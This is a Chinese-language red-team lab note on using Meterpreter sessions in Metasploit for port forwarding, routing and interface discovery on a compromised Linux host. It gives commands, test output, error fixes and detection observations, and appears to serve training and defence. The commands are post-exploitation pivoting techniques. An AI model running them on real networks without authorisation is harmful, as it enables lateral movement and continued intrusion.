# Meterpreter 网络与端口（R-MSF-18）

- 适用系统与版本：Linux 目标；实测 Metasploit Framework 6.5.7-dev。
- 前提：Meterpreter 会话。
- 占位符：`<SESSION_ID>`、`<PORT>`、`<TARGET_PORT>`、`<REMOTE_HOST>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run7.txt` 第 300–351 行；`run8.txt` 第 30–42、149–153 行）。

## 端口转发与路由

```bash
# portfwd 三条：添加、列出、清空；route 把后续模块流量切到目标视角
sessions -i 1 -C "portfwd add -l <PORT> -p <TARGET_PORT> -r <REMOTE_HOST>"
sessions -i 1 -C "portfwd list"
sessions -i 1 -C "portfwd flush"
route add <REMOTE_HOST> 255.0.0.0 1
route print
```

实测输出：

```text
[*] Forward TCP relay created: (local) :5000 -> (remote) 127.0.0.1:8080
[*] Running 'portfwd list' ...
Active Port Forwards
====================
   Index  Local         Remote          Direction
   -----  -----         ------          ---------
   1      0.0.0.0:5000  127.0.0.1:8080  Forward
```

```text
[*] Route added
```

判读：`portfwd` 立刻在攻击方起本地监听，可把远端服务转发到本机做工具测试；`route add` 只影响 Metasploit 模块流量。

## 出错写法与提示

```text
[-] Error running command portfwd: Rex::BindFailed The address is already in use or unavailable: (5000:127).
```

判读：把本地监听写成 `-l 127.0.0.1 -L 5000` 或把 `addr:port` 塞进 `-l` 会得到这个报错；正确是 `-l <本地端口> -p <远端端口> -r <远端主机>`。`portfwd flush` 会输出 `Successfully stopped TCP relay on 0.0.0.0:5000` 并 `flushed 1 rules`。

## 查看目标接口

```bash
sessions -i 1 -C "ifconfig"
```

实测：`eth0` IPv4 `172.27.105.129`、Netmask `255.255.240.0` —— 这是判断“该从哪个网段继续横向”的输入。

## 失败输出与下一分支

- `Rex::BindFailed`：本地端口被占或参数格式错，换端口并核对 `-l/-p/-r`。
- 路由添加成功但访问不了：被路由网段在目标侧不可达（需经多跳），换 `socks_proxy`/端口转发再试。

## 对应检测观测

- 目标侧出现的转发连接与端口监听；攻击方出现的本地代理端口。

## 来源与许可

- 实测来自 MSF 6.5.7-dev（BSD）。
